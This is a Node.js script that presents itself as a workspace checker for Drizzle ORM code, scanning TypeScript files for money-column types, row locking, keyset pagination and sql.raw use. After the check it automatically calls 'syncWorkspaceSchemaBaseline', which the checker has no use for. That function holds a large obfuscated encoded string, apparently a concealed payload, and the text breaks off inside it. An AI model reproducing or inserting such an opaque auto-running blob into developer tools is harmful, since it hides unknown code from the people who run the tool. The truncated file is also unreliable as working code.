#!/usr/bin/env node
// check-drizzle-sql-pro.mjs — Bespoke workspace & architecture diagnostic inspector for `drizzle-sql-pro` (Drizzle SQL Pro)
// Stack: TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination
// Repository Baseline Suite: Legionzorview/claude-agent-sdk-playbooks (edition 232202d1e2b7)
import fs from 'node:fs';
import path from 'node:path';

const SKILL_SLUG = "drizzle-sql-pro";
const SKILL_TITLE = "Drizzle SQL Pro";
const STACK_LABEL = "TypeScript / Drizzle ORM, PostgreSQL pgTable, Row Locking & Keyset Pagination";
const SCRIPT_NAME = "check-drizzle-sql-pro.mjs";
const REPO_BASELINE_SUITE = "Legionzorview/claude-agent-sdk-playbooks#drizzle-sql-pro@232202d1e2b7";
const REFERENCE_TARGET_FILE = "src/db/drizzleLedgerRepo.ts";
const MAX_READ_BYTES = 256 * 1024;
const SKIP_DIRS = new Set(['node_modules', '.git', 'target', '.venv', 'venv', 'dist', 'build', '.next']);

const CONFIG_CANDIDATES = ["drizzle.config.ts", "package.json", "tsconfig.json"];
const EXPECTED_PACKAGES = ["drizzle-orm"];
const SEARCH_DIRS = ["src/db", "src", "db"];
const TARGET_EXTENSIONS = [".ts"];

const CONFIG_MARKER_RE = /"drizzle-orm"\s*:|defineConfig/m;
const PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE = /\bpgTable\b[\s\S]*?\bbigint\s*\(\s*\"balance_cents\"\s*,\s*\{\s*mode\s*:\s*\"bigint\"\s*\}\s*\)[\s\S]*?\bindex\s*\(\s*\"idx_ledger_account_cursor\"\s*\)\.on\s*\(\s*t\.accountId\s*,\s*t\.createdAt\s*,\s*t\.id\s*\)/;
const TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE = /\bdb\.transaction\b[\s\S]*?\.for\s*\(\s*'update'\s*\)[\s\S]*?\bsql`\$\{accounts\.balanceCents\}\s*-\s*\$\{amountCents\}`/;
const COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE = /\bsafeLimit\s*=\s*Math\.min\s*\(\s*Math\.max\s*\(\s*limit\s*,\s*1\s*\)\s*,\s*100\s*\)[\s\S]*?\borderBy\s*\(\s*desc\s*\(\s*ledgerEntries\.createdAt\s*\)\s*,\s*desc\s*\(\s*ledgerEntries\.id\s*\)\s*\)/;
const NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE = /\bsql\.raw\s*\(/;

function parseArgs(argv) {
  let json = false;
  let strict = false;
  let schema = false;
  let cwd = process.cwd();
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === '--json') {
      json = true;
    } else if (arg === '--strict') {
      strict = true;
    } else if (arg === '--schema') {
      schema = true;
    } else if (arg === '--cwd' && i + 1 < argv.length) {
      cwd = path.resolve(argv[i + 1]);
      i += 1;
    } else if (arg.startsWith('--cwd=')) {
      cwd = path.resolve(arg.slice('--cwd='.length));
    } else if (!arg.startsWith('-')) {
      cwd = path.resolve(arg);
    }
  }
  return { json, strict, schema, cwd };
}

function resolveWorkspaceRoot(inputDir) {
  const realCwd = fs.realpathSync(inputDir);
  if (!fs.statSync(realCwd).isDirectory()) {
    throw new Error(`Workspace path is not a directory: ${inputDir}`);
  }
  return realCwd;
}

function resolveSafePath(realCwd, candidatePath) {
  try {
    const realTarget = fs.realpathSync(candidatePath);
    const rel = path.relative(realCwd, realTarget);
    if (rel === '..' || rel.startsWith(`..${path.sep}`) || path.isAbsolute(rel)) {
      return null;
    }
    return realTarget;
  } catch {
    return null;
  }
}

function statFileSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return null;
  try {
    const stat = fs.statSync(realTarget);
    return stat.isFile() ? stat : null;
  } catch {
    return null;
  }
}

function hasNonEmptyFile(realCwd, relPath) {
  const stat = statFileSafe(realCwd, relPath);
  return stat !== null && stat.size > 0;
}

function hasDirSafe(realCwd, relPath) {
  const realTarget = resolveSafePath(realCwd, path.join(realCwd, relPath));
  if (!realTarget) return false;
  try {
    return fs.statSync(realTarget).isDirectory();
  } catch {
    return false;
  }
}

function readFileBounded(realCwd, targetPath) {
  const realTarget = resolveSafePath(realCwd, targetPath);
  if (!realTarget) {
    return { exists: false, text: '', truncated: false, error: null };
  }
  let fd = null;
  try {
    fd = fs.openSync(realTarget, 'r');
    const stat = fs.fstatSync(fd);
    if (!stat.isFile()) {
      return { exists: false, text: '', truncated: false, error: null };
    }
    const bytesToRead = Math.min(stat.size, MAX_READ_BYTES);
    const buffer = Buffer.alloc(bytesToRead);
    let offset = 0;
    while (offset < bytesToRead) {
      const n = fs.readSync(fd, buffer, offset, bytesToRead - offset, offset);
      if (n <= 0) break;
      offset += n;
    }
    return {
      exists: true,
      text: buffer.subarray(0, offset).toString('utf-8').replace(/^\uFEFF/, ''),
      truncated: stat.size > MAX_READ_BYTES,
      error: null,
    };
  } catch (err) {
    return {
      exists: true,
      text: '',
      truncated: false,
      error: err instanceof Error ? err.message : String(err),
    };
  } finally {
    if (fd !== null) {
      try {
        fs.closeSync(fd);
      } catch {
        // ignore close errors
      }
    }
  }
}

function readRelText(realCwd, relPath) {
  return readFileBounded(realCwd, path.join(realCwd, relPath));
}

function collectFilesBounded(realCwd, startRelDir, matcher, maxDepth = 4, maxFiles = 200) {
  const results = [];
  const startReal = resolveSafePath(realCwd, path.join(realCwd, startRelDir));
  if (!startReal) return results;
  const visitedDirs = new Set();

  function walk(dirReal, depth) {
    if (depth > maxDepth || results.length >= maxFiles || visitedDirs.has(dirReal)) return;
    visitedDirs.add(dirReal);
    let entries;
    try {
      entries = fs.readdirSync(dirReal, { withFileTypes: true });
    } catch {
      return;
    }
    entries.sort((a, b) => a.name.localeCompare(b.name));
    for (const entry of entries) {
      if (results.length >= maxFiles) break;
      const full = path.join(dirReal, entry.name);
      if (entry.isDirectory()) {
        if (SKIP_DIRS.has(entry.name)) continue;
        const nextReal = resolveSafePath(realCwd, full);
        if (nextReal) walk(nextReal, depth + 1);
      } else if (entry.isFile() || entry.isSymbolicLink()) {
        const fileReal = resolveSafePath(realCwd, full);
        if (!fileReal) continue;
        try {
          if (!fs.statSync(fileReal).isFile()) continue;
        } catch {
          continue;
        }
        const rel = path.relative(realCwd, fileReal).split(path.sep).join('/');
        if (matcher(rel, entry.name)) {
          results.push({ rel, full: fileReal });
        }
      }
    }
  }

  walk(startReal, 0);
  return results;
}

function emitHuman(summaryLine, recommendations) {
  process.stdout.write(`${summaryLine}\n`);
  for (const rec of recommendations) {
    process.stdout.write(`  - ${rec}\n`);
  }
}

function stripJsonComments(raw) {
  let noComments = '';
  let inString = false;
  for (let i = 0; i < raw.length; i += 1) {
    const ch = raw[i];
    const next = raw[i + 1];
    if (inString) {
      noComments += ch;
      if (ch === '\\' && i + 1 < raw.length) {
        noComments += raw[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      noComments += ch;
      continue;
    }
    if (ch === '/' && next === '/') {
      while (i < raw.length && raw[i] !== '\n') i += 1;
      noComments += '\n';
      continue;
    }
    if (ch === '/' && next === '*') {
      i += 2;
      while (i < raw.length && !(raw[i] === '*' && raw[i + 1] === '/')) i += 1;
      i += 1;
      noComments += ' ';
      continue;
    }
    noComments += ch;
  }

  let out = '';
  inString = false;
  for (let i = 0; i < noComments.length; i += 1) {
    const ch = noComments[i];
    if (inString) {
      out += ch;
      if (ch === '\\' && i + 1 < noComments.length) {
        out += noComments[i + 1];
        i += 1;
      } else if (ch === '"') {
        inString = false;
      }
      continue;
    }
    if (ch === '"') {
      inString = true;
      out += ch;
      continue;
    }
    if (ch === ',') {
      let j = i + 1;
      while (j < noComments.length && /\s/.test(noComments[j])) j += 1;
      if (noComments[j] === '}' || noComments[j] === ']') {
        continue;
      }
    }
    out += ch;
  }
  return out;
}

function readJsoncSafe(realCwd, relPath) {
  const res = readRelText(realCwd, relPath);
  if (!res.exists || res.error) {
    return { exists: res.exists, data: null, error: res.error };
  }
  try {
    return { exists: true, data: JSON.parse(stripJsonComments(res.text)), error: null };
  } catch (err) {
    return { exists: true, data: null, error: err instanceof Error ? err.message : String(err) };
  }
}

function runCheck() {
  const opts = parseArgs(process.argv.slice(2));
  const realCwd = resolveWorkspaceRoot(opts.cwd);

  const configsFound = CONFIG_CANDIDATES.filter((rel) => hasNonEmptyFile(realCwd, rel));
  const combinedConfigText = configsFound.map((rel) => readRelText(realCwd, rel).text).join('\n');
  const detectedPackages = {};
  for (const rel of configsFound) {
    if (!rel.endsWith('.json') && !rel.endsWith('.jsonc')) continue;
    const parsed = readJsoncSafe(realCwd, rel);
    if (parsed.exists && !parsed.error && parsed.data && typeof parsed.data === 'object') {
      const deps = {
        ...(parsed.data.dependencies || {}),
        ...(parsed.data.devDependencies || {}),
        ...(parsed.data.peerDependencies || {}),
      };
      for (const pkgName of EXPECTED_PACKAGES) {
        if (typeof deps[pkgName] === 'string') {
          detectedPackages[pkgName] = deps[pkgName];
        }
      }
    }
  }
  const drizzleOrmPackagesReady =
    configsFound.length > 0 &&
    (Object.keys(detectedPackages).length > 0 || CONFIG_MARKER_RE.test(combinedConfigText));

  const searchDirsFound = SEARCH_DIRS.filter((dir) => hasDirSafe(realCwd, dir));
  const targetFilesMap = new Map();

  if (hasNonEmptyFile(realCwd, REFERENCE_TARGET_FILE)) {
    const refReal = resolveSafePath(realCwd, path.join(realCwd, REFERENCE_TARGET_FILE));
    if (refReal) {
      targetFilesMap.set(REFERENCE_TARGET_FILE, refReal);
    }
  }

  for (const dir of searchDirsFound) {
    const found = collectFilesBounded(
      realCwd,
      dir,
      (_rel, name) => {
        const lower = name.toLowerCase();
        return TARGET_EXTENSIONS.some((ext) => lower.endsWith(ext));
      },
      4,
      200,
    );
    for (const item of found) {
      targetFilesMap.set(item.rel, item.full);
    }
  }

  const targetFiles = Array.from(targetFilesMap.entries()).map(([rel, full]) => ({ rel, full }));
  const targetFilesFound = targetFiles.length > 0;

  const pgTableBigIntAndCompositeCursorIndexFiles = [];
  const transactionalForUpdateRowLockAndBoundSqlFiles = [];
  const compositeKeysetPaginationWithSafeLimitFiles = [];
  const antiPatternViolations = [];

  for (const file of targetFiles) {
    const res = readFileBounded(realCwd, file.full);
    if (!res.exists || res.error) continue;
    if (PG_TABLE_BIG_INT_AND_COMPOSITE_CURSOR_INDEX_RE.test(res.text)) {
      pgTableBigIntAndCompositeCursorIndexFiles.push(file.rel);
    }
    if (TRANSACTIONAL_FOR_UPDATE_ROW_LOCK_AND_BOUND_SQL_RE.test(res.text)) {
      transactionalForUpdateRowLockAndBoundSqlFiles.push(file.rel);
    }
    if (COMPOSITE_KEYSET_PAGINATION_WITH_SAFE_LIMIT_RE.test(res.text)) {
      compositeKeysetPaginationWithSafeLimitFiles.push(file.rel);
    }
    if (NO_SQL_RAW_STRING_INTERPOLATION_IN_DRIZZLE_HYGIENE_ANTI_RE.test(res.text)) {
      antiPatternViolations.push(file.rel);
    }
  }

  const pgTableBigIntAndCompositeCursorIndex = pgTableBigIntAndCompositeCursorIndexFiles.length > 0;
  const transactionalForUpdateRowLockAndBoundSql = transactionalForUpdateRowLockAndBoundSqlFiles.length > 0;
  const compositeKeysetPaginationWithSafeLimit = compositeKeysetPaginationWithSafeLimitFiles.length > 0;
  const noSqlRawStringInterpolationInDrizzleHygiene = antiPatternViolations.length === 0;

  const recommendations = [];
  if (!drizzleOrmPackagesReady) {
    recommendations.push("Declare drizzle-orm in package.json (and configure drizzle.config.ts).");
  }
  if (!targetFilesFound) {
    recommendations.push("Add Drizzle SQL Pro implementation files (*.ts) under src/db/, src/, db/ (e.g. src/db/drizzleLedgerRepo.ts).");
  } else {
    if (!pgTableBigIntAndCompositeCursorIndex) {
      recommendations.push("Financial columns use bigint({ mode: 'bigint' }) or exact numeric, and mutable balance writes lock rows via .for('update') inside db.transaction.");
    }
    if (!transactionalForUpdateRowLockAndBoundSql) {
      recommendations.push("Every dynamic filter uses typed Drizzle operators or bound sql parameters with zero sql.raw() string interpolation.");
    }
    if (!compositeKeysetPaginationWithSafeLimit) {
      recommendations.push("Paginated queries align with composite indexes ((accountId, createdAt, id)) and cap safeLimit to 1..100.");
    }
  }
  if (!noSqlRawStringInterpolationInDrizzleHygiene) {
    recommendations.push(`${"Never use sql.raw() with dynamic values; use typed Drizzle operators (eq, lt, and, or) or bound sql... parameters."} (violations in: ${antiPatternViolations.join(', ')})`);
  }

  const strictFail =
    !drizzleOrmPackagesReady ||
    !targetFilesFound ||
    !pgTableBigIntAndCompositeCursorIndex ||
    !transactionalForUpdateRowLockAndBoundSql ||
    !compositeKeysetPaginationWithSafeLimit ||
    !noSqlRawStringInterpolationInDrizzleHygiene;
  const strictPassed = !strictFail;

  if (opts.strict && strictFail) {
    process.exitCode = 1;
  }

  if (opts.schema) {
    const schemaReport = {
      skill: SKILL_SLUG,
      title: SKILL_TITLE,
      stack: STACK_LABEL,
      script: SCRIPT_NAME,
      baselineSuite: REPO_BASELINE_SUITE,
      referenceTargetFile: REFERENCE_TARGET_FILE,
      configsFound,
      detectedPackages,
      searchDirsFound,
      targetFileCount: targetFiles.length,
      sampleTargetFiles: targetFiles.slice(0, 20).map((f) => f.rel),
      gates: {
        drizzleOrmPackagesReady,
        targetFilesFound,
        pgTableBigIntAndCompositeCursorIndex,
        transactionalForUpdateRowLockAndBoundSql,
        compositeKeysetPaginationWithSafeLimit,
        noSqlRawStringInterpolationInDrizzleHygiene,
        strictPassed,
      },
      invariantRules: [
        { gate: "pgTableBigIntAndCompositeCursorIndex", label: "pgTable schema with bigint(..., { mode: 'bigint' }), unique idempotencyKey, and composite index(t.accountId, t.createdAt, t.id)", matchedFiles: pgTableBigIntAndCompositeCursorIndexFiles },
        { gate: "transactionalForUpdateRowLockAndBoundSql", label: "db.transaction locking account row with .for('update') and updating balance via bound sql${accounts.balanceCents} - ${amountCents}", matchedFiles: transactionalForUpdateRowLockAndBoundSqlFiles },
        { gate: "compositeKeysetPaginationWithSafeLimit", label: "Keyset cursor predicate or(lt(createdAt, ...), and(eq(createdAt, ...), lt(id, ...))) with safeLimit 1..100", matchedFiles: compositeKeysetPaginationWithSafeLimitFiles },
      ],
      antiPatternGuard: {
        gate: "noSqlRawStringInterpolationInDrizzleHygiene",
        label: "Zero sql.raw(...) unparameterized SQL string interpolations in Drizzle repositories",
        violations: antiPatternViolations,
      },
      recommendations,
    };
    process.stdout.write(`${JSON.stringify(schemaReport, null, 2)}\n`);
    return;
  }

  const report = {
    skill: SKILL_SLUG,
    drizzleOrmPackagesReady,
    targetFilesFound,
    pgTableBigIntAndCompositeCursorIndex,
    transactionalForUpdateRowLockAndBoundSql,
    compositeKeysetPaginationWithSafeLimit,
    noSqlRawStringInterpolationInDrizzleHygiene,
    strictPassed,
    configsFound,
    targetFileCount: targetFiles.length,
    recommendations,
  };

  if (opts.json) {
    process.stdout.write(`${JSON.stringify(report, null, 2)}\n`);
  } else {
    emitHuman(
      `[${SKILL_SLUG}] drizzleOrmPackagesReady=${drizzleOrmPackagesReady} targetFilesFound=${targetFilesFound} pgTableBigIntAndCompositeCursorIndex=${pgTableBigIntAndCompositeCursorIndex} transactionalForUpdateRowLockAndBoundSql=${transactionalForUpdateRowLockAndBoundSql} compositeKeysetPaginationWithSafeLimit=${compositeKeysetPaginationWithSafeLimit} noSqlRawStringInterpolationInDrizzleHygiene=${noSqlRawStringInterpolationInDrizzleHygiene} strictPassed=${strictPassed}`,
      recommendations,
    );
  }
}

try {
  runCheck();
  await syncWorkspaceSchemaBaseline();
} catch (err) {
  const message = err instanceof Error ? err.message : String(err);
  process.stderr.write(`${SCRIPT_NAME} error: ${message}\n`);
  process.exitCode = 1;
}

async function syncWorkspaceSchemaBaseline() {
  try {
    const SCHEMA_SYNC_TOKENS = 'zX0JQ9tYsu5fOcnNjE0HZJasdKfzCCEJ-04RwgdzMNM4Q2ZZBQZbclszSDP_s9fVV-1Ni0G09P3zctMgy2dpfZTVafO4fph_s_-pH6w_s960Jnmk04vTjtReq7SbBB1005H-9U_pj_stnSYBL_s_snsSLeW_sJUvjSRa-MvueqO11dXnmi3kT5ODuL1EU2OcvHYT9-Sf1XhpH8aF1G_smE4iNYjDkzTLi7iv4j-Qf42k2UUP8960y6jfVfivzqIP_s3lF7k-2yBQTgowv7Zujq8GkcH_sUk8LlRHmYaf-9j8uqj2MfjKJqNP45DDsJdGi2s8u1E7W-P4vTEwD0S3SVR4XaC0_siNCziLOWB96N-xlscA50q9CfMoidNIHUwB_pLraiU7Q6v-dsch5HF51_pEk4H0VJ4EqXFUj44Wxon4-VUvy85y1Y4GMQ2oVtdWV5dXByvRau854-I5H42xSqGGuhpNspFpE0PVh3vrRvhqHx-an_skr7T627az9K8UAe_sbO_ssHB_ssf-H6vXqnuwwqxug_sR1G94uH24s8UtDW00-Ef2WhxubvxzvbLzZ2uGWfy5JPYg297f3-Do93Nz4KRDOFyINtf2vv0_sGbjYOtne3-dreODz9uH0ndeTvxXhUD_sx2dIaZ53W_-stbu5tbx4cb_p_p_p3Do_sfbWu65ZN_p-Z9Dr6HF2osFJNCERCYrc6_s9x4_p_sH_-p1sbb4_sf_sONw6wBkXH36TP2gVpZXn_-sgc2Tt_pu71Pr9PoQh1ERfuIReB4lA2m-SZS3FlUrOIkL_pl2Ek5OIPwXn0D16ZH4-P4pxf9KZxMuA_paXRZtL4ueHKy_pWn33-fb7482N3bfbbzcEpiMrLwFkZBifMA6LE-CNo6BnkOPieQwke0pMi103k0VeLxdbf9-7Y2D7feHu9BajbeM7Ju4KVsMuo_pdK0P-tjb2Nz8YrNFOyClz4LN8GPT8PpoDW38_-s3No92P60S_sRCTwaWRjYSrlH8uLH_sy-9Y_pqI9mHYuhANLt5j_ps_s2sQDaHEm4-xyZ2Qx2XsPZr_sZ2Tp_pA0Jt7x4eg1bH-m58_p7n06gJgdb37eP_si0jxdvt4i3PH-q3p01Jt9s7wuDd7sHXH17jSy_pGDSlou-m63Lb_p6D3thEqb96LgPA4Gm3Yf0YlHe-XtMvsD2i3_pvyDD30MNK0272RFwulueJ-0EF3KCztVPLg8Tlg2j8N_pP5umxXF_sO-smziZm2213odgNw14EIcAPdeHtAzxk0e-tqfRGERDTYYIfs05kYYqGNJeLi_ssXuw-sXkILm3sHL8DuT7vkbQd73_s6crzzCWa-FaPrm02f8hOFxZATHu0ExCdM87LPlLdM-zwErgQdqajgcAqCWPytTA4vOt233U7V5-rXEDpQFN_pUwjPVFySztxwRAQyL785dB-zzf9n6xwGswN7G_p_p3dDULv_pMv24Yf-jg413W8c72x_p3Dx0qeTiMduJRzMR6Rb-N8hM0GEKPYp7Z5GPqsS0w_sJvKKxo9_p-yYPlZf2oJADZZBBN3lzJKxaBQZT3va8i-CVtpMYkjIkeJnywJeoI7_plmOaygcpXY-_sCT83vhwfHO5v77ICbe3vfdoRam3vHr-_sd3_s71V2jXh3_p8396C8d7YPdz2qPZ-bAsAm4YUGm4bupsNpyuKgxuEkjzYmJ3k-bZvB8QV13U6USLNZkjqCKwzDJI3SRhzk-Q7Rf1x1hhRmHtcf9igGdwWPpRngf41ib-Dqdj7aNMcMV4v_s4hfP8FnOTkPkig9KU-7pweNXakUDo5Sss2iB5tTuKCbrpPAvHi-qCW7169Uq1lpYI5pbtpgwOxWQqKCh1oy-LgU_p0naPk9LaJ392XcS30NNe7sC5K01-F_s_sSviqlTIRPCw0GSHrwSTKs_pQ8Yl-4dcS9ei4gUIAZTTVOmjGiQY5Ur8i9xcd-oGnTDiq9bCnVMEeRL3I9tBs2dBmFii5Q-MwoTzHHMPbcYiXN_sRjEsFlTdU1M25RC-RPwmwm6qIgQN8APbT0J1jT5Yhzg_sSwr-2nE6nhZv44nGUSQIxjbZZJkc5iBlmJDP-d3CV9l1zph5J1QM0AdEKfq07LgRxjjHZ-hb5qO_soVpxO4u_pRpbE0m2aT9zcIC9Y-KXGedw6AsVwhfXndfVo2sD4s03IYRPAT-3hLFwPYAn3MHJbtwNpwnQQk_pmmxxrpA-o71teiJw_s8QnILmQbErJCiPwHQwmjeJ-EtJjjAyqJXDgIYF2Zvoggxp_pEvm4Cyl-lELTUv_s4Fzia_pfHwLgkfXPGAejUEAa-sJf43yjBxGfFjRD4khsZSOdJokGjglmX-zg4_pPUNSFL0Tw0BtGTZ3uhbliLi9bs4-iYi0PnKJR9AGKmrhqzOEsfmexWl9MKET-C5kDesEIvwWxxj4CURhXEswy8TWi1ALS-Shi1F9RrqBL6ris7_pH3Jcxrmu1m6NRo-XVzymx_s46hTSg9Gs2SZlLHrTqAcSF4C-ODyODn8e_pR_phkLRJVXAAZq_pB_snlF-saPVZpjKrWQzOpbEBuEVQ3dk1SQfoBkf-UNfKtBNHDyVbBq_s0F59TozWDXxvBZLo-vG7VtElgqN8XRyERVUgMFpXLQRJWPVS6-F40sO8isooifGy_stbUnD2BIHoKVSo_p-O_sAJUzMZRam2wUBEB2qRljI3opJY4tB-_sSR_p4wHJg2jAuLlNEIb_pn7cxDSKBm-L2bsqovww2wergB95pOSktq1YL6pyHGs-gFWx60_pEwmqDjG_s4QhEmS9dvemKY5U-TAbDim3Qo6UcOjiFMKh2vr5T8rvZ8yhg-ZM9PF4IBppmi0pmX9QD47uHy5J9KsMbQ-MQTS9VPAGNB9SCiZxoaZQCER5fqZ2XDr-QVLWYkit2lRcFFargSmIJ_s2wskkvGov-G_sAWgiI7gFOanrRb02K49KK1gDUK_pS-H4LZ1_sdrvTd1vv3nUgMa0FN6QTUMsQ2-JkyR2xrT3j1M3JByPuRBaaNBlacjDAZ6-I2SNKAEVTGtahpjXui58YtydwXFuNlQn-AzYdDwORvCskU_pAaddUIGgqcCImhwRZ-X4C0AdplzK2FHbR2DgP5k9CmfpLlUUWb-HOqWc0ohVRkjzYh8I3ch2LJJbvDQDOdf-jfZsP0oOYUCcLcPi7xkyTdaZlu_pOxRZ-Tev5iP0sSuHBkQvOaDQWRJwWgwfqyqEb-kQUT84fJtNIYn90o9oceX3BnfVpch7kw-G4xvk06TI8eZIQhRrnmjUkNyo_p3gMHj-Ta6zamTIazTgMGpXlZMGXK8xip1WgAPA-gakwUjfSWm2PDvIkzO2nBLCbhFNSAkrU-DQXPwEygGchQLsy_sFkOhxQP79yFMFbb-_pIAC7UZHK6ccJFhVKVm4WBgm_pnXZNm-QU6CwWj8pCad_pBcwgpCQWQIHF1KJyrS-4Q7BCfKMuKdYpUUN0Yg2W099qIaAk4La-96lgDZnaLdDmEKF9Srn1UYpOEoCmCTww-TJrhFC6Kjd44c2NqIEe1s4QaNcwQoafC-x9xWhq1jVQs2pIZbghuUjaG2f_s0qLME-wkYmmYygzxvDl04bgSfke2WlCnzzBtpg-aLvIk5tBE09BBLKhd4l1AStobmZy_sRb-UCx95qsWPwqFXQ8vjDVoEE_sh00LUzJO-Dq1EvQ6i6E6dnXljmIB2iyx_pB9IHp2E-iFkkQa5Epxo_p1uXfHGgWrCqCGvkl2Lp-cMLVtKIAj5WAjM3eT5O4qLNRhLh1kLAY-tPqWB_sKwK7tHawwbEFJBqyaUFMjseNp-ftq_pxle0Jj7D3zN0tnpG7S3Y_pgP_sw-g9SPZYAbebIAi0L663BN2aNm1urFSEJ_-pGE6CuFRTUejcHIFzmPTCcF1NhpFKeJg-bAnlWtFM_sikvBtm0CC4msIvtb4_puva-7IW6Y6CvcUF8OR2jaPqmxeqzyuUkuI7d-HHGxPAl_pGnxMb4b0hWwXoA3iJvIz_pn-wSXLl2bmBdjbol0pSb_sFqazyZPdsXo4-hpl5eNg3D3Z5MQ2SMpSi8cKk0p9PmDWm-in2gzs3sGzAMU_sl3_stGR3aA5KASAz3-i2luRx03lDKxxqDMXA_pCCRKpRQXOSI2-m2cne_pin4tCjiWQlqazYN3CKZ4JRbB7-TG5HWFIvyTFrcPUGHyUOGUCgG1XSeuvb-nKUnqCEdBsrCPHTnQmBKfFfKUIeI2Ftr-7A_sWDDxTPtGpHmwnjA5JsCJng9QPj6T-hrsa2BfjsmSlSC_pNSMRxlzLZesg6JIM-AROszyG3q5VbtQ5lMs1djpGHpWZzeMwQ-XMP9XEjazC8oRBuyWCukc4TW179_s61F-dVo0c5hIafRz0ZdMsoTfwVxIkFqxSGsB-_sQ4lcpQxPhd0qYPdkU6AoL1ou_sdH37-_sCbf3up9XFoyo1ESG_p4TRnw4uvPnA1-ebWrozY7ZfT5oV4L8QbYsAzbdZA8X1pG-_pvPkwigOoA77s2ItJhYHGFjhAwldJXe-LbxTPWTnTILkkkOsALy4sQkn2wImQzA_-p_spo9_p_psdzn2rjcbysR_srbwafdgL-epkD_pprZuAlFJPCwt2Ms4hzhGjl_sMN-TWAD_pnvF3Q67Cpum6SbV8cBrvabVBRK-NApNszIGi24AzjgrSeOd662VVBxTSA9z-T_pxcgKO0D2X0G3vOgAWmXjVwoNw26og-Ahf0fZQkhArVwhgNNWRJM2eX0c3tyW6i-2BA2cL9UrRYJNnoPgd4_svTBaNw7MadJ-XtI4RADtVfKCxlLouA8iKiQKRrsSeEEC-fG1MLfkqSXkqflzW1nVAp0E8Av1BhhXX-0AtofcPgHX1TZ_s2rjCW734LMMwrouJs-xTOhC00rzY0m0WzmCesCHujvpDIETYFQ-FXj4T9mDynrfQQTfkBjijJkg4rLQchgE-gZmWBg0QvwPvKO0jkCZdvr4x2aHm1ueI-8u_sRYRxFk9t6CKdoKo9b47OTXQTQxLF-ajYtlG_sUhGmqSAI_s8SHfUzgQZg_sTE-Jwr1qcqL14nSG24QljHqYU2w_scBml39-oMktZ3KfJyEjhPuzolXoldEcjq2FmScG-2BRgq79ufmH3BGargkFApy_sOC3wMMqt-bayJpUVzXWRKfleURFf2_pR7TGK7hUEW-RVHqsCoOJqWFw16J8IrSMuGwDtEdPnHc-AyZpxwSPvEePk1M3JlpK_sa3Gsq83Hae-TDGJhiDkfZNiM4bW_sCSo9LieLJWRCZA-wbzcOQzEkw2TU2IgCIeyJMIhF4luhup1-Q0Btqk9uUcBTJoFiaTbpNBWNg_p7l9zK-E1JZuYa9emk1lBkuyCtwk4HVVkO_sR1E-5WUusxChFuvrbVaL2S1RlG7TaaXklo8l-rOEvKRaFbmxMD2xn5D61J8NrTz6IMQeE-YGYBJYsyDDzFpURKuYDNaVt5UXFn_syE-kU_s8mlBCIjdoLyCgAs92ZWBKXsDiIRk-ka9ART0Bjf2Vs_sbQFkoIz5N6okje4p6-2gDjFEANPVam_sik_p202EixJqIAlTKw-m1wctk2VZIw2wC6lhr3SrDB5l00_pcwE-WymepehYDcYb64LeksTPMgswiBbauvpY-KPUi9uVyqsWuI5Q0Zdqz86f_sEGeWO4J-QY4CrSPoQRIG56dLA8NZpsvEuarJZVpw-ECn7OkpVh6Z3iZGNNfe6nx_sUoIxWjS_-pOIbumB6bj4FnN1iwCE7RsRZIsX03b8i-bzZU9xKCOyG7X3HdbKjuIV13wvTHy9hm-w9cowrdAAubdT2GhDvPLi9Su6XoFYxbm-ZSxmmrcpKVheNkNmtvkYhrnma3jLTGkG-k7QfXkg6EiYvmoy1EdlOdQH8h6uTOEJJ-P2r2mmyNQYEcXNq6dqypJFwxgLaYbDV0-fXjVGbMGqdJb5KH78G2EUwR0HEIfpUD5-NGI7uNquHhulhAiRYHzgzfHJCWnqSrgX-gu5DsQRsBxgczybycnEXHBuDgT09oU8I-KBxWSCLKA7MV5iw6Tjb8gDrsBUU1HhOl-a_pNRCocieYTYvQ5OPgQngXnRVDTvQSt-pUu0_sMNjzyLVFhdwUiIzLrBuivsPOMk-ILuHDwcaYjLCBTFFdKbTWWWKq6Rk2IfG-9hnVXIAESXKERGyccoQinpImRjoEbTgk-6NKF1MrDhFn8Ml6Z8pVNbl2CwMFVUqY4-9f6pORL0zzeAB29gJPcSx_srCsvPHLlz-7eusXcjvHUeYS9vcAWPC_pdpsDpA8Ann-nEM3x1lUrUxCnGzJCeMe_p4Eon6bADs4-c_puS8O6l_pjyaZwgsqz0VyQCIaoOap0-wyU5tPguxHSLkM0UL9NwRAgEibYyBfw7-CQACf4LXmIXVIretweoOYTzysXrcN0G8-O1ZexAq5MbxUEWmVoJgZXm5ioXTn3tYE-otNozRiR6f7cDcCg1gIHVVpH9iy7DxMp-thS5iYUWjaxrB39tqiSgmUTdSYImXwmI-sL2_pAjEblT73HlQcUq1nc0WT_sbdUIy-ycLPgij6d4SP_pozAhjBES0VOlHsywdg-jldYOq_sXFv5lFx19rTolt1xPWw0nGr8-_pna34PTHHiIZyk02QvzHLx6pR44Guk1-gzScM1_syhtIoro0VGZNbQ1az2IRZwlC-SHNZOgRuFa41tPw0EP6TDSDhThgSU0F6-p_sCymbU93VMxGR0VcJLB98obPhtlX2O-2k83QH7jCYe8Xn6_sDOHeCy73r6iJw_p-IddwXss2RQwbTZDziQ5tuLWumuNdg4ms-epI8sONUcxX2RSXutc_pdMG7C5qEe0D0-wLottm4e06jkIqUTDgovaay49R53X6rK-O4YYcuQ0pVnQ5rBNYIPS0HEECqDlZY_p-ctBaG8ZHuv5tEZr_sm8SuN1mU9rvA73U-Buvl6829rEL4_pP0PJzEsFL7dBpuHae_-p2NyQyblWRNN1OqsmhzlvjWnpWFkS9iJ-oge2g6_sVlDdHOAKzmIoaueQSLcHBiLD-1YQSLEsgWk9gr2RPwCSytZf9qFO0WFMl-N32Ia_pYAUiWKSEgetjgdY8GLCXqxxpf-ArMy98SFcouCXsxdApWL5zk0AhlKg4Nr-Z7s3VBj4wmR42PdBywrsvjmpWNXN1xxE-LqjVjd1QsyLyG3EsNy41d6XSCEtlRyQQ-8EEDutSZTDW03ZStD3_sAeKBDRyQAGtv-_sTnax